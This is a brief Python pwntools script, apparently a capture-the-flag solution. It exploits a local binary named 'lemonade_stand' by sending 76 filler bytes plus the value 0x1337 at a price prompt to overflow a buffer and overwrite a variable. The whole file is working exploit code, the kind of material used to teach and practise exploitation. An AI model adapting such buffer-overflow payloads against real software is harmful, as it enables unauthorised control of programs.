#!/usr/bin/env python3
from pwn import *

context.binary = elf = ELF('./lemonade_stand', checksec=False)
context.gdb_binary = "pwndbg"
context.terminal = ["ptyxis", "--"]

p = process(elf.path)

# gdb.attach(p)

p.recvuntil(b"price:")

payload = flat(
    b"A"*76,
    0x1337
)

p.send(payload + b"\n")

p.interactive()
